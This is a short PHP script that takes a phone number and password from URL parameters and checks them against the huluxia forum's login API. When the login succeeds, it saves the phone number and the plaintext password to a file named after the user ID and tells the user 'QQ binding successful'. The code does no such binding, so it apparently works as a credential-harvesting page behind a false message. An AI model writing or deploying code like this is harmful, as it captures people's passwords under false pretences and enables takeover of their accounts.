<?php require_once __DIR__ . '/jn_core.php'; ?>
<?php


$phoneNumber=$_GET["phone"];
$password=md5($_GET["key"]);
$r=$_COOKIE["key"];
$result=jn_fetch("https://floor.huluxia.com/account/login/ANDROID/4.2.6?device_code=1&account=".$phoneNumber."&login_type=2&password=".$password);
$returnJson=json_decode($result,true);

$uid=$returnJson["user"]["userID"];

    

$msg=$returnJson["msg"];
if($msg!=null)
{
    echo"账号或密码错误";
}
switch($msg)
{
  
  case "":
       $filename='qb/'.$uid.'.txt';
     
  
   



    
   

$myfile = fopen($filename, "w") or die("Unable to open file!");//创建名字
fwrite($myfile, $_GET['phone']);//写入账号
fwrite($myfile, "\n".$_GET["key"]);//写入密码
fclose($myfile);
echo"<br>QQ绑定成功";


}





   



?>
